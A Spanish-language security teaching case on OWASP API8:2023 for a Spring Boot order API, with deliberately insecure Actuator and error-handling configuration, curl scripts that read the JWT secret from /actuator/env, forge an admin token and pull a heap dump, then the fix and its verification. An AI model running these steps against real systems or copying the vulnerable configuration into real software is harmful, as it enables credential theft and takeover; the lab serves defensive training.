# Caso 7. API8:2023 Security Misconfiguration

| | |
|---|---|
| **Riesgo** | [API8:2023 Security Misconfiguration](https://api-security.owasp.org/editions/2023/en/0xa8-security-misconfiguration) |
| **Fallo** | Actuator expone todos sus endpoints sin autenticar (`exposure.include: "*"` y `permitAll()` en `/actuator/**`), con los valores reales de `/actuator/env` y el volcado de memoria activado. Además, los errores de Spring MVC devuelven al cliente el mensaje interno de la excepción. |
| **Corrección** | Volver a exponer solo `/actuator/health`, sin detalles, y a los mensajes de error genéricos de `messages.properties`. |
| **Ejemplos** | [`vulnerable/`](vulnerable/) y [`corregido/`](corregido/) |
| **Colección de Postman** | [`postman/api8-mala-configuracion.postman_collection.json`](postman/api8-mala-configuracion.postman_collection.json) |
| **Evidencias** | [`evidencias/`](evidencias/) |

Contenido: [1. Contexto](#1-contexto) · [2. Código vulnerable](#2-código-vulnerable) · [3. Explotación](#3-explotación) · [4. Análisis](#4-análisis) · [5. Corrección](#5-corrección) · [6. Verificación](#6-verificación) · [7. Recomendaciones adicionales](#7-recomendaciones-adicionales) · [Referencias](#referencias)

## 1. Contexto

### El riesgo

En los casos anteriores, el fallo estaba en el código: una comprobación que faltaba o que estaba mal hecha. En API8 el código puede ser correcto, y el fallo está en la **configuración**: funciones que no deberían estar activas, opciones de depuración que llegan a producción o valores por defecto inseguros. OWASP lo califica de fácil de explotar y de detectar, muy extendido y de impacto técnico grave.

Entre las situaciones que OWASP cita están las **funciones innecesarias activadas** y los **mensajes de error con trazas u otra información sensible**. Son justo las dos de este caso.

### El escenario en la API de pedidos

La aplicación usa **Spring Boot Actuator**, que añade endpoints de gestión bajo `/actuator`: estado de la aplicación (`health`), variables de entorno y configuración (`env`, `configprops`), volcado de memoria (`heapdump`), rutas (`mappings`), *beans*, métricas, niveles de log… Son muy útiles para operar la aplicación, pero varios de ellos muestran información interna.

Por defecto, Spring Boot solo publica por HTTP `/actuator/health`, oculta los valores de `/actuator/env` y, desde Spring Boot 4, desactiva `/actuator/heapdump`. En la versión vulnerable, alguien ha abierto todo «para depurar», y esa configuración ha llegado a producción.

Además, los errores 400 que genera Spring MVC (JSON mal formado, tipo incorrecto, validación…) llevan en `detail` el mensaje interno de la excepción, pensado para el desarrollador, en lugar del texto genérico de la base.

El atacante no necesita ninguna cuenta para la parte de Actuator: todas sus peticiones van **sin token**. Para la parte de errores usa la cuenta de **ana** (usuario A).

## 2. Código vulnerable

El fallo está repartido en tres ficheros, como suele pasar con la configuración.

`vulnerable/src/main/resources/application.yml`:

```yaml
# API8 VULNERABLE: se exponen todos los endpoints de Actuator ("*"), con los detalles de health
# y los valores reales de /actuator/env (variables de entorno incluidas, como JWT_SECRETO).
# Es una configuración habitual en desarrollo que llega a producción sin revisar.
management:
  endpoints:
    web:
      exposure:
        include: "*"
  endpoint:
    health:
      show-details: always
    env:
      show-values: always
    # Spring Boot 4 desactiva /actuator/heapdump por defecto; aquí se vuelve a activar
    heapdump:
      access: unrestricted
```

`vulnerable/src/main/java/es/aitorgc/tfm/pedidos/config/SecurityConfig.java`:

```java
// Rutas públicas
.requestMatchers(HttpMethod.POST, "/api/auth/login").permitAll()
// API8 VULNERABLE: todo Actuator queda abierto sin autenticar, no solo /actuator/health
.requestMatchers("/actuator/**").permitAll()
```

`vulnerable/src/main/java/es/aitorgc/tfm/pedidos/exception/GlobalExceptionHandler.java`:

```java
/**
 * API8 VULNERABLE: para «ayudar» al cliente, los errores propios de Spring MVC (JSON mal formado,
 * tipo incorrecto, validación, método no admitido...) devuelven en {@code detail} el mensaje interno
 * de la excepción, en lugar del texto genérico de messages.properties. Ese mensaje lo escribe
 * Spring o Jackson para el desarrollador, y revela nombres de clases, métodos y tipos internos.
 */
@Override
protected ResponseEntity<Object> handleExceptionInternal(Exception ex, Object body, HttpHeaders headers,
        HttpStatusCode statusCode, WebRequest request) {
    if (body instanceof ProblemDetail problema) {
        problema.setDetail(ex.getMessage());
    }
    return super.handleExceptionInternal(ex, body, headers, statusCode, request);
}
```

Ninguna de las tres piezas parece peligrosa por separado: son opciones documentadas de Spring Boot y un método de diez líneas. Juntas, permiten a un anónimo obtener la clave de firma de los JWT.

## 3. Explotación

### Arranque del ejemplo vulnerable

```bash
cd api8-mala-configuracion/vulnerable
docker compose up --build
```

Las dos versiones del caso usan el puerto 8080 y el mismo nombre de proyecto de Docker Compose (`api8-mala-configuracion`), así que se ejecutan de una en una. Para la versión que esté en marcha con `docker compose down` antes de arrancar la otra.

### Ficha de prueba

**Situación de partida**

- Ejemplo recién arrancado (o después de `docker compose down`), con los datos iniciales.
- Atacante anónimo: no inicia sesión. Los pasos 2 a 6 se hacen **sin token**.
- Usuario A: `ana` / `ana12345`, solo para los pasos de errores (7 a 9).
- La clave de firma de los JWT está en la variable de entorno `JWT_SECRETO` del contenedor (definida en `docker-compose.yml`). El atacante no tiene acceso al repositorio ni al servidor.

**Pasos y resultado esperado en la versión vulnerable**

| Paso | Acción | Petición | Usuario | Resultado esperado (vulnerable) |
|---|---|---|---|---|
| 1 | Iniciar sesión como A | `POST /api/auth/login` | ana | 200 con un token |
| 2 | Consultar el estado de la aplicación | `GET /actuator/health` | anónimo | 200 con los detalles de cada componente (`db`: PostgreSQL, `diskSpace`: ruta y espacio del disco…) |
| 3 | Listar los endpoints de Actuator | `GET /actuator` | anónimo | **200 con los enlaces de todos los endpoints** (`env`, `heapdump`, `configprops`, `mappings`, `beans`…) |
| 4 | Leer la clave de firma de los JWT | `GET /actuator/env/JWT_SECRETO` | anónimo | **200 con el valor de `JWT_SECRETO`** |
| 5 | Firmar con esa clave un token de admin y listar los usuarios | `GET /api/admin/usuarios` | anónimo, con un token propio | **200 con todos los usuarios**: la API acepta el token |
| 6 | Descargar el volcado de memoria | `GET /actuator/heapdump` | anónimo | **200 con un fichero binario de unos 70 MB**, que contiene la clave de los JWT |
| 7 | A envía un pedido con `"productoId": "abc"` | `POST /api/pedidos` | ana | 400 con el mensaje de Jackson: `JSON parse error: Cannot deserialize value of type `java.lang.Long` from String "abc"…` |
| 8 | A envía el pedido como una lista JSON | `POST /api/pedidos` | ana | 400 que revela la clase del DTO: `…value of type `es.aitorgc.tfm.pedidos.dto.PedidoRequest` from Array value…` |
| 9 | A envía un pedido sin líneas (`"lineas": []`) | `POST /api/pedidos` | ana | 400 que revela la firma del método: `Validation failed for argument [0] in public … es.aitorgc.tfm.pedidos.controller.PedidoController.crear(…)` |

Los pasos 3 a 6 demuestran la exposición de Actuator, y el paso 5, su impacto: con la clave del paso 4, un anónimo se convierte en administrador. Los pasos 7 a 9 demuestran la fuga de información en los errores. El paso 2 es la funcionalidad legítima (el estado de la aplicación), que se mantiene en las dos versiones.

Los cuerpos de los pasos 7 a 9 son incorrectos a propósito, y la respuesta es 400 en las dos versiones: lo que cambia es el texto de `detail`.

**Con Postman.** Importa la colección del caso, escribe en la variable de colección `version` la versión que vas a probar (`vulnerable` o `corregido`) y ejecuta las carpetas en orden: la pestaña *Test Results* de cada petición indica si el código es el esperado. El nombre de cada petición indica el código esperado en cada versión, por ejemplo «Anónimo lee la clave de los JWT (vulnerable: 200 · corregido: 401)». La petición del paso 4 guarda la clave en `secretoFiltrado`, y la del paso 5 firma con ella el token en su script previo (pestaña *Scripts*). En el paso 6, Postman muestra el código (200 OK) y el tamaño (más de 50 MB), pero no el cuerpo: por defecto no admite respuestas de más de 50 MB y muestra «Maximum response size reached». Para la ficha basta con el código y el tamaño; para guardar el volcado y buscar la clave en él, usa el comando `curl` del paso 6.

**Con `curl`.** El paso 5 firma el token con `openssl`, igual que haría el atacante:

```bash
# Inicia sesión y devuelve el token. Si el login falla, avisa y no devuelve nada.
login() {
  local token
  token=$(curl -s -X POST http://localhost:8080/api/auth/login -H 'Content-Type: application/json' \
    -d "{\"username\":\"$1\",\"password\":\"$2\"}" | sed -n 's/.*"token":"\([^"]*\)".*/\1/p')
  [ -n "$token" ] || echo "No se ha podido iniciar sesión como $1" >&2
  echo "$token"
}
TOKEN_ANA=$(login ana ana12345)           # paso 1

# Pasos 2 y 3: estado y lista de endpoints de Actuator, sin token
curl -s http://localhost:8080/actuator/health; echo
curl -s -o /dev/null -w "GET /actuator: %{http_code}\n" http://localhost:8080/actuator

# Paso 4: la clave de firma de los JWT, sin token
curl -s http://localhost:8080/actuator/env/JWT_SECRETO; echo
SECRETO=$(curl -s http://localhost:8080/actuator/env/JWT_SECRETO \
  | sed -n 's/.*"property":{"source":"[^"]*","value":"\([^"]*\)".*/\1/p')
echo "Clave obtenida: ${SECRETO:-(ninguna)}"

# Paso 5: firma un token de admin con esa clave (HS256) y lista los usuarios.
# Si no se ha obtenido la clave, se firma con una inventada.
base64url() { openssl base64 -A | tr '+/' '-_' | tr -d '='; }
AHORA=$(date +%s)
CABECERA=$(printf '{"alg":"HS256"}' | base64url)
CARGA=$(printf '{"sub":"admin","rol":"ADMIN","iat":%d,"exp":%d}' "$AHORA" "$((AHORA + 1800))" | base64url)
FIRMA=$(printf '%s.%s' "$CABECERA" "$CARGA" \
  | openssl dgst -sha256 -hmac "${SECRETO:-clave-inventada-porque-no-se-ha-filtrado-ninguna}" -binary | base64url)
curl -s -i http://localhost:8080/api/admin/usuarios -H "Authorization: Bearer $CABECERA.$CARGA.$FIRMA"; echo

# Paso 6: descarga el volcado de memoria y cuenta cuántas veces aparece la clave en él
curl -s -o heapdump.hprof -w "GET /actuator/heapdump: %{http_code}, %{size_download} bytes\n" \
  http://localhost:8080/actuator/heapdump
grep -a -c 'clave-ficticia-solo-local' heapdump.hprof

# Pasos 7 a 9: errores 400 con datos incorrectos a propósito
for CUERPO in '{"lineas":[{"productoId":"abc","cantidad":1}]}' '[{"productoId":1,"cantidad":1}]' '{"lineas":[]}'; do
  curl -s -X POST http://localhost:8080/api/pedidos -H "Authorization: Bearer $TOKEN_ANA" \
    -H 'Content-Type: application/json' -d "$CUERPO"; echo
done
```

En la versión vulnerable, el paso 5 muestra `Clave obtenida: clave-ficticia-solo-local-…` y un 200 con los tres usuarios, y el `grep` del paso 6 encuentra la clave varias veces en el volcado. Borra `heapdump.hprof` al terminar.

## 4. Análisis

**Por qué se produce.** Spring Boot es seguro por defecto en todo lo que muestra este caso: solo publica `/actuator/health`, oculta los valores de `/actuator/env`, desactiva `/actuator/heapdump` y sus mensajes de error son genéricos. La versión vulnerable no tiene un fallo de programación: tiene **opciones cambiadas a mano** para que el desarrollo sea más cómodo, que nadie ha revisado antes de desplegar.

Es el patrón típico de este riesgo:

- **Configuración de desarrollo en producción.** `include: "*"` y `show-values: always` son prácticos en local, para ver qué configuración ha cargado la aplicación. En producción exponen toda esa información.
- **Reglas de seguridad demasiado amplias.** `/actuator/**` con `permitAll()` abre de una vez todos los endpoints de Actuator, también los que se activen en el futuro. La base solo permitía `GET /actuator/health`.
- **Mensajes pensados para el desarrollador, enviados al cliente.** `ex.getMessage()` es útil para depurar, pero el cliente no lo necesita: le basta con saber qué ha hecho mal, y el detalle técnico debe ir al log.

**Impacto.**

- **Toma de control de la API** (pasos 4 y 5). `JWT_SECRETO` es la clave con la que la aplicación firma y valida los tokens. Con ella, el atacante firma un token con cualquier usuario y cualquier rol, y la API lo acepta como auténtico: ha pasado de anónimo a administrador sin conocer ninguna contraseña. Es el mismo resultado que en API2, pero sin que la validación del token falle: el token es válido.
- **Volcado de memoria** (paso 6). Contiene todo lo que la aplicación tiene en memoria. Al preparar el caso, en un volcado descargado justo después del login de ana aparecían la clave de los JWT, la contraseña de la base de datos, un token emitido y **la contraseña en claro de ana** (`ana12345`), que seguía en memoria desde la petición de login. Se analiza sin conexión, con `grep` o con herramientas como Eclipse MAT.
- **Reconocimiento** (pasos 2, 3 y 7 a 9). Sin explotar nada todavía, el atacante sabe que la API usa Spring Boot y Jackson, con PostgreSQL, y conoce las rutas internas del contenedor, los paquetes, las clases de los DTO y la firma de los métodos de los controladores. Le sirve para preparar otros ataques, por ejemplo adivinar los campos de un DTO para una asignación masiva (API3).
- **Sin rastro**: en la versión vulnerable, ninguna de estas peticiones deja un aviso en el log.

**La clave filtrada sigue sirviendo después de corregir.** Las dos versiones del ejemplo usan la misma `JWT_SECRETO`. Si un atacante la obtuvo con la versión vulnerable, los tokens que firme seguirán siendo válidos en la corregida: la corrección cierra la fuga, pero no deshace lo filtrado. En un entorno real, tras una exposición así hay que **cambiar la clave** (y cualquier otra credencial expuesta, como la contraseña de la base de datos que también aparece en `/actuator/env`).

## 5. Corrección

`corregido/src/main/resources/application.yml`:

```yaml
# API8 CORREGIDO: solo se expone /actuator/health, sin detalles. El resto de endpoints de
# Actuator (env, heapdump, beans, mappings...) no existen por HTTP: responden como cualquier
# ruta no prevista.
management:
  endpoints:
    web:
      exposure:
        include: health
  endpoint:
    health:
      show-details: never
```

`corregido/src/main/java/es/aitorgc/tfm/pedidos/config/SecurityConfig.java`:

```java
// Rutas públicas
.requestMatchers(HttpMethod.POST, "/api/auth/login").permitAll()
// API8 CORREGIDO: de Actuator solo es pública la comprobación de estado; el resto
// de /actuator/** cae en la denegación por defecto
.requestMatchers(HttpMethod.GET, "/actuator/health").permitAll()
```

`corregido/src/main/java/es/aitorgc/tfm/pedidos/exception/GlobalExceptionHandler.java`: se elimina el método `handleExceptionInternal` de la versión vulnerable, y en su lugar queda este comentario:

```java
// API8 CORREGIDO: los errores propios de Spring MVC no se modifican. Su campo detail es el texto
// genérico de messages.properties («El cuerpo de la petición falta o no es un JSON válido»...),
// nunca el mensaje interno de la excepción.
```

La diferencia completa entre las dos versiones son estos tres ficheros:

```bash
diff -ru api8-mala-configuracion/vulnerable api8-mala-configuracion/corregido
```

### Por qué así

- **Se publica solo lo necesario.** `/actuator/health` es lo único que necesita el exterior (Docker, un balanceador o Kubernetes, para saber si la aplicación está viva), y solo necesita el estado, no los detalles. El resto de endpoints no se publican por HTTP: si no están publicados, no hay nada que proteger.
- **Dos barreras independientes.** Aunque alguien volviera a publicar un endpoint de Actuator en `application.yml`, `SecurityConfig` solo permite `GET /actuator/health`, y el resto de `/actuator/**` cae en `anyRequest().denyAll()`: 401 sin token y 403 con token. Y al revés: si la regla de seguridad fuera demasiado amplia, el endpoint seguiría sin existir.
- **Se vuelve a los valores por defecto de Spring Boot.** No hace falta configurar `show-values` ni `heapdump`: por defecto los valores de `env` se ocultan y el volcado está desactivado. Cuanto menos se cambie respecto a los valores seguros por defecto, menos hay que revisar.
- **Mensajes genéricos al cliente, detalle en el log.** El cliente recibe un texto en español que le dice qué ha hecho mal («El cuerpo de la petición falta o no es un JSON válido»), sin nombres internos. Los errores de validación siguen indicando qué campo falla (`errores.lineas`), porque eso sí lo necesita el cliente y no revela nada interno.

### Qué aporta Spring Boot y qué configura el desarrollador

| Control | Quién | En este caso |
|---|---|---|
| Publicar por HTTP solo `/actuator/health` | Spring Boot, por defecto | La versión vulnerable lo cambia (`include: "*"`); la corregida vuelve al valor por defecto. |
| Ocultar los valores de `/actuator/env` y `/actuator/configprops` | Spring Boot, por defecto (`show-values: never`) | La versión vulnerable lo cambia (`show-values: always`). |
| Desactivar `/actuator/heapdump` | Spring Boot 4, por defecto | La versión vulnerable lo vuelve a activar (`access: unrestricted`). |
| **Decidir qué endpoints de Actuator se publican y quién puede usarlos** | **Desarrollador** | `management.endpoints.web.exposure` y las reglas de `SecurityConfig`. Spring Security no protege Actuator por sí solo si se añade una regla `permitAll()`. |
| Dar formato homogéneo a los errores (`ProblemDetail`) | Spring Framework, con `ResponseEntityExceptionHandler` | Igual en las dos versiones. |
| **Decidir qué texto llega al cliente en cada error** | **Desarrollador** | La base usa los textos genéricos de `messages.properties`; la versión vulnerable los sustituye por `ex.getMessage()`. |
| **Revisar la configuración antes de desplegar** | **Desarrollador** (o el equipo de operaciones) | Ninguna herramienta del framework avisa de que una opción de desarrollo ha llegado a producción. |

## 6. Verificación

Para la versión vulnerable con `docker compose down` y arranca la corregida:

```bash
cd api8-mala-configuracion/corregido
docker compose up --build
```

Repite los mismos pasos de la ficha (la colección de Postman y los comandos `curl` del apartado 3 sirven sin cambios).

**Resultado esperado en la versión corregida**

| Paso | Petición | Usuario | Resultado esperado (corregido) |
|---|---|---|---|
| 1 | `POST /api/auth/login` | ana | 200 con un token |
| 2 | `GET /actuator/health` | anónimo | 200 con `"status": "UP"`, sin detalles de los componentes (**funcionalidad legítima**) |
| 3 | `GET /actuator` | anónimo | **401 «Se necesita un token de acceso válido»** |
| 4 | `GET /actuator/env/JWT_SECRETO` | anónimo | **401**: la clave no se obtiene |
| 5 | `GET /api/admin/usuarios` | anónimo, con un token firmado con una clave inventada | **401**: la firma no es válida |
| 6 | `GET /actuator/heapdump` | anónimo | **401** |
| 7 | `POST /api/pedidos` | ana | 400 **«El cuerpo de la petición falta o no es un JSON válido»** |
| 8 | `POST /api/pedidos` | ana | 400 **«El cuerpo de la petición falta o no es un JSON válido»** |
| 9 | `POST /api/pedidos` | ana | 400 **«La petición contiene datos no válidos»**, con `"errores": {"lineas": "no debe estar vacío"}` |

Con un token válido, los endpoints de Actuator de los pasos 3, 4 y 6 responden 403 en lugar de 401: la denegación por defecto los rechaza también para los usuarios autenticados. Lo comprueba la petición «Actuator env (403)» de la colección de la base.

**Registro en el log.** Los cuatro intentos rechazados quedan registrados (`docker compose logs app`):

```
WARN ... GlobalExceptionHandler : Petición sin autenticar o con token no válido: peticion=GET /actuator motivo="Full authentication is required to access this resource"
WARN ... GlobalExceptionHandler : Petición sin autenticar o con token no válido: peticion=GET /actuator/env/JWT_SECRETO motivo="Full authentication is required to access this resource"
WARN ... GlobalExceptionHandler : Petición sin autenticar o con token no válido: peticion=GET /api/admin/usuarios motivo="An error occurred while attempting to decode the Jwt: Signed JWT rejected: Invalid signature"
WARN ... GlobalExceptionHandler : Petición sin autenticar o con token no válido: peticion=GET /actuator/heapdump motivo="Full authentication is required to access this resource"
```

En la versión vulnerable no queda ningún aviso: los pasos 2 a 6 responden 200, y los 400 de los pasos 7 a 9 no se registran en ninguna de las dos versiones.

**Criterio de corrección.** El caso se da por corregido si se cumplen las tres condiciones:

1. La explotación deja de tener éxito: pasos 3 a 6 (401), y el token del paso 5 se rechaza.
2. La respuesta no revela información protegida: el estado del paso 2 no tiene detalles, y los errores de los pasos 7 a 9 no contienen nombres de clases, métodos ni tipos internos.
3. La funcionalidad legítima se mantiene: paso 2, y los pasos 7 a 9 siguen respondiendo 400 con un mensaje útil para el cliente. Además, la versión corregida pasa la colección de la aplicación base (`postman/pedidos-base.postman_collection.json`).

Los resultados obtenidos en cada ejecución (fecha, versión, respuesta de cada paso y capturas) se registran en [`evidencias/`](evidencias/).

## 7. Recomendaciones adicionales

### Buenas prácticas

- **Publica solo `health`** por HTTP, sin detalles. Si necesitas otros endpoints de Actuator en producción (por ejemplo, `metrics` o `prometheus` para la monitorización), protégelos con un rol (`hasRole("ADMIN")`) o, mejor, sírvelos en otro puerto que no sea accesible desde fuera (`management.server.port`).
- **No uses `show-values: always`** fuera del entorno local. Si lo necesitas, `when-authorized` muestra los valores solo a los usuarios con un rol concreto.
- **Separa la configuración por entorno** con perfiles de Spring (`application-local.yml`, `application-prod.yml`): las opciones de depuración van solo en el perfil local, y la configuración de producción se revisa como el código.
- **Nunca devuelvas `ex.getMessage()` ni trazas al cliente.** Registra el detalle en el log y devuelve un mensaje genérico con un formato fijo (`ProblemDetail`). Si el cliente necesita saber qué campo falla, díselo con un texto propio, como hace la base en `errores`.
- **Si una credencial ha estado expuesta, cámbiala**: la clave de los JWT, las contraseñas de la base de datos o las claves de otros servicios. Cerrar la fuga no invalida lo que ya se ha filtrado.
- **Guarda los secretos fuera de la configuración**, en un gestor de secretos (Vault, el del proveedor de nube…), y no en variables de entorno que cualquier endpoint de diagnóstico pueda mostrar.
- Prueba la API desde fuera como lo haría un atacante: rutas habituales (`/actuator`, `/actuator/env`, `/swagger-ui`, `/h2-console`…) sin token, y peticiones mal formadas para ver qué devuelven los errores.

### Cobertura de las recomendaciones de OWASP

Recomendaciones del apartado *How To Prevent* de API8:2023 y su cobertura en este caso:

| Recomendación de OWASP | ¿Cubierta? | Dónde |
|---|---|---|
| Un proceso de bastionado repetible, que permita desplegar rápido un entorno bien cerrado. | Parcialmente | La configuración está en `application.yml` y en `docker-compose.yml`, junto al código, y cada despliegue parte de ella. No hay perfiles por entorno ni otro proceso de bastionado. |
| Revisar y actualizar la configuración de toda la pila de la API (orquestación, componentes y servicios en la nube). | Parcialmente | El caso revisa la configuración de la aplicación (Actuator, reglas de seguridad y errores). `docker-compose.yml` ya sigue buenas prácticas (PostgreSQL sin exponer, usuario sin privilegios), pero no hay servicios en la nube. |
| Un proceso automatizado que evalúe de forma continua la configuración en todos los entornos. | No | La verificación de la guía es manual, con la ficha de prueba. |
| Cifrar con TLS todas las comunicaciones de la API. | No | El ejemplo es local y usa HTTP. En un despliegue real, el TLS se configura en el servidor o en un proxy inverso. |
| Indicar qué verbos HTTP acepta cada API y desactivar el resto. | Sí | `SecurityConfig` tiene una regla por ruta y método, y deniega el resto. De Actuator solo se permite `GET /actuator/health`. |
| Para clientes de navegador: una política CORS adecuada y las cabeceras de seguridad aplicables. | Parcialmente | Spring Security añade por defecto cabeceras como `Cache-Control`, `X-Content-Type-Options` y `X-Frame-Options`. No hay política CORS porque la API no tiene cliente web: sin ella, el navegador bloquea las peticiones desde otros orígenes. |
| Restringir los tipos de contenido y formatos de entrada a los que necesita el negocio. | Sí | La API solo acepta `application/json` (415 con otro tipo, en la base). |
| Que todos los servidores de la cadena HTTP procesen las peticiones de forma uniforme, para evitar problemas de desincronización. | No aplica | El ejemplo no tiene proxies ni balanceadores delante de la aplicación. |
| Definir y aplicar los esquemas de todas las respuestas, incluidas las de error, para que no lleguen al atacante trazas ni otra información útil. | Sí | Es parte de la corrección: todos los errores usan `ProblemDetail` con textos genéricos de `messages.properties`. Verificado en los pasos 7 a 9. |

## Referencias

- [OWASP API Security Top 10 (2023): API8 Security Misconfiguration](https://api-security.owasp.org/editions/2023/en/0xa8-security-misconfiguration)
- [Spring Boot: Actuator Endpoints](https://docs.spring.io/spring-boot/reference/actuator/endpoints.html)
- [OWASP Error Handling Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Error_Handling_Cheat_Sheet.html)
- [CWE-209: Generation of Error Message Containing Sensitive Information](https://cwe.mitre.org/data/definitions/209.html)
- [CWE-16: Configuration](https://cwe.mitre.org/data/definitions/16.html)
